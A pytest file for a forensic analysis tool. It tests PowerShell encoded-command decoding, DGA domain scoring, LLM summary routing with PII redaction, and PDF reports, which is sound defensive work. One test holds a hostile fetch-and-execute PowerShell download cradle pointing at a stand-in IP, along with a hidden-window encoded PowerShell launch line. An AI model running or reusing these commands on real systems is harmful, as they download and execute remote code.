"""
tests/test_ai.py
Tests for offline ML anomaly detection (ml_detector.py), multi-provider AI &
interactive Copilot (ai_summary.py), intel.py ML integration, and PDF reporting.
"""

import base64
import os
import sys
import tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
sys.path.insert(0, os.path.join(ROOT, "webapp", "backend"))

import ai_summary  # noqa: E402
import intel  # noqa: E402
import ml_detector  # noqa: E402
from analysis import build_timeline  # noqa: E402
from correlation import find_correlations  # noqa: E402
from demo_data import build_demo_evidence  # noqa: E402
from report_generator import generate_report  # noqa: E402


def test_decode_powershell_utf16le_and_risk_detection():
    # Demo payload from demo_data.py: Write-Host "demo payload"
    demo_cmd = "powershell.exe -nop -w hidden -enc VwByAGkAdABlAC0ASABvAHMAdAAgACIAZABlAG0AbwAgAHAAYQB5AGwAbwBhAGQAIgA="
    decoded = ml_detector.decode_encoded_commands(demo_cmd)
    assert len(decoded) == 1
    assert decoded[0]["encoding"] == "utf-16le"
    assert 'Write-Host "demo payload"' in decoded[0]["decoded_text"]

    # High-risk download cradle + IEX encoded in UTF-16LE
    evil_script = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.77/stage.ps1')"
    b64 = base64.b64encode(evil_script.encode("utf-16-le")).decode("ascii")
    res = ml_detector.decode_encoded_commands(f"powershell.exe -EncodedCommand {b64}")
    assert len(res) == 1
    assert res[0]["risk_severity"] == "high"
    assert "203.0.113.77" in res[0]["extracted_ips"]
    assert "http://203.0.113.77/stage.ps1" in res[0]["extracted_urls"]


def test_dga_domain_scorer_separates_dga_from_benign():
    dga = ml_detector.score_domain_dga("xk3j9q2vbn7ptz4w.top")
    benign = ml_detector.score_domain_dga("www.microsoft.com")
    assert dga["score"] >= 0.72
    assert dga["classification"] in ("likely_dga", "likely_tunneling")
    assert benign["score"] < 0.25
    assert benign["classification"] == "benign"


def test_ml_analysis_quiet_on_clean_host():
    clean = {
        "running-processes": [
            {"pid": 4, "name": "System", "exe": "Unknown", "cmdline": ""},
            {"pid": 100, "name": "svchost.exe", "exe": "C:\\Windows\\System32\\svchost.exe", "cmdline": "svchost.exe -k netsvcs"},
        ],
        "dns-cache": [{"hostname": "www.microsoft.com", "data": "1.2.3.4"}],
    }
    res = ml_detector.run_ml_analysis(clean)
    assert res["anomalies"] == []
    assert res["decoded_payloads"] == []

    analyzed = intel.analyze(clean)
    assert analyzed["risk"]["level"] == "Low"
    assert analyzed["risk"]["score"] < 15


def test_ml_and_intel_on_demo_evidence():
    ev = build_demo_evidence()
    tl = build_timeline(
        browser_history=ev["browser-history"],
        usb_devices=ev["usb-history"],
        event_logs=ev["event-logs"],
        recycle_bin_items=ev["recycle-bin"],
        recent_files=ev["recent-files"],
    )
    corrs = find_correlations(tl)
    res = intel.analyze(ev, corrs, [{"id": 1, "kind": "ip", "value": "203.0.113.77"}], timeline_rows=tl)

    assert res["risk"]["level"] == "Critical"
    assert {"T1070.001", "T1059.001", "T1036.005", "T1568.002", "T1048", "T1136.001"} <= {
        d["technique_id"] for d in res["detections"]
    }
    assert any(d["source"] == "ml" for d in res["detections"])
    assert len(res["ml"]["decoded_payloads"]) >= 1
    assert len(res["ml"]["timeline_bursts"]) >= 1
    assert len(res["ml"]["recovery_triage"]) >= 1
    assert len(res["ml"]["suggested_iocs"]) >= 1


def test_ai_summary_backward_compatible_and_rich_offline():
    ai_summary.configure_ai(provider="offline")
    # 3-arg legacy call
    basic = ai_summary.generate_summary(
        ["Odd-hour activity: Failed Login (4625) at 2026-07-20 02:10:00"],
        [{"pattern": "USB followed by file/browser activity", "description": "USB at 04:57 followed by browser."}],
        {"Computer Name": "TEST-PC", "Report Generated": "2026-07-28 10:00:00"},
    )
    assert basic["provider"] == "offline"
    assert basic["risk_level"]
    assert ai_summary.DISCLAIMER in basic["narrative"]

    # Rich call with demo evidence
    ev = build_demo_evidence()
    tl = build_timeline(
        browser_history=ev["browser-history"],
        usb_devices=ev["usb-history"],
        event_logs=ev["event-logs"],
        recycle_bin_items=ev["recycle-bin"],
        recent_files=ev["recent-files"],
    )
    corrs = find_correlations(tl)
    intel_res = intel.analyze(ev, corrs, timeline_rows=tl)
    rich = ai_summary.generate_summary(
        ["Odd-hour logon"],
        corrs,
        ev["system-info"],
        evidence=ev,
        detections=intel_res["detections"],
        timeline_rows=tl,
        custody_status={"valid": True, "entries": 14, "broken_at": None},
    )
    assert rich["kill_chain_phases"]
    assert rich["prioritized_actions"]
    assert rich["decoded_payloads"]
    assert "Write-Host" in rich["narrative"]


def test_copilot_qa_and_snippet_decoder():
    ai_summary.configure_ai(provider="offline")
    ev = build_demo_evidence()
    tl = build_timeline(
        browser_history=ev["browser-history"],
        usb_devices=ev["usb-history"],
        event_logs=ev["event-logs"],
        recycle_bin_items=ev["recycle-bin"],
        recent_files=ev["recent-files"],
    )
    corrs = find_correlations(tl)
    intel_res = intel.analyze(ev, corrs, timeline_rows=tl)
    bundle = ai_summary.build_summary_bundle(
        ["Failed login cluster"],
        corrs,
        ev["system-info"],
        detections=intel_res["detections"],
        evidence=ev,
        timeline_rows=tl,
        custody_status={"valid": True, "entries": 15, "broken_at": None},
    )

    q_ps = ai_summary.answer_investigation_question("Decode and explain the PowerShell commands", bundle, evidence=ev, timeline_rows=tl)
    assert "Write-Host" in q_ps["answer"]

    q_exfil = ai_summary.answer_investigation_question("What data was exfiltrated via USB or cloud?", bundle, evidence=ev, timeline_rows=tl)
    assert "SanDisk" in q_exfil["answer"]

    q_cust = ai_summary.answer_investigation_question("Check chain of custody integrity", bundle, evidence=ev, timeline_rows=tl)
    assert "valid=True" in q_cust["answer"]

    snip = ai_summary.analyze_command_snippet(
        "powershell.exe -nop -w hidden -enc VwByAGkAdABlAC0ASABvAHMAdAAgACIAZABlAG0AbwAgAHAAYQB5AGwAbwBhAGQAIgA="
    )
    assert snip["risk"] in ("Medium", "High", "Critical")
    assert len(snip["decoded_payloads"]) == 1


def test_multi_provider_llm_routing_and_redaction(monkeypatch):
    captured = {}

    def fake_post(url, payload, headers, timeout=25):
        captured["url"] = url
        captured["payload"] = payload
        if "generativelanguage.googleapis.com" in url:
            return {"candidates": [{"content": {"parts": [{"text": "Gemini brief: verified indicators."}]}}]}
        if "openai.com" in url or "chat/completions" in url:
            return {"choices": [{"message": {"content": "OpenAI brief: verified indicators."}}]}
        if "anthropic.com" in url:
            return {"content": [{"type": "text", "text": "Anthropic brief: verified indicators."}]}
        raise RuntimeError("unexpected URL")

    monkeypatch.setattr(ai_summary, "_http_post_json", fake_post)

    # Test Gemini + PII redaction
    ai_summary.configure_ai(provider="gemini", api_key="fake-gemini-key", model="gemini-2.5-flash", redact=True)
    st = ai_summary.get_ai_status()
    assert st["mode"] == "gemini"
    assert st["llm_available"] is True

    res = ai_summary.generate_summary(
        ["Suspicious login for j.mercer from 10.0.4.42"],
        [],
        {"Computer Name": "SECRET-HOST", "Current User": "j.mercer", "Report Generated": "2026-07-28 10:00:00"},
    )
    assert res["provider"] == "gemini"
    assert "Gemini brief" in res["narrative"]
    sent_prompt = captured["payload"]["contents"][0]["parts"][0]["text"]
    assert "SECRET-HOST" not in sent_prompt
    assert "10.0.4.42" not in sent_prompt
    assert "[HOST]" in sent_prompt

    # Test OpenAI
    ai_summary.configure_ai(provider="openai", api_key="fake-openai-key", model="gpt-4o-mini", redact=False)
    res2 = ai_summary.generate_summary(["Flag 1"], [], {"Computer Name": "PC1", "Report Generated": "2026-07-28"})
    assert res2["provider"] == "openai"

    # Test graceful fallback to offline when provider raises
    def broken_post(url, payload, headers, timeout=25):
        raise ConnectionError("offline")

    monkeypatch.setattr(ai_summary, "_http_post_json", broken_post)
    res3 = ai_summary.generate_summary(["Flag 1"], [], {"Computer Name": "PC1", "Report Generated": "2026-07-28"})
    assert res3["provider"] == "offline"

    # Reset config
    ai_summary.configure_ai(provider="auto", model="", api_key="", base_url="", redact=False)


def test_pdf_report_handles_special_chars_and_decoded_payloads():
    ev = build_demo_evidence()
    ai_summary.configure_ai(provider="offline")
    summary = ai_summary.generate_summary(
        ["Command had <script> & special chars"],
        [],
        ev["system-info"],
        evidence=ev,
    )
    with tempfile.TemporaryDirectory() as tmp:
        out_pdf = os.path.join(tmp, "ai_report.pdf")
        path = generate_report(
            system_info=ev["system-info"],
            browser_history=ev["browser-history"],
            usb_devices=ev["usb-history"],
            event_logs=ev["event-logs"],
            hash_result=None,
            investigation_summary="Test AI PDF",
            output_path=out_pdf,
            ai_summary=summary,
        )
        assert os.path.isfile(path)
        with open(path, "rb") as f:
            assert f.read(4) == b"%PDF"
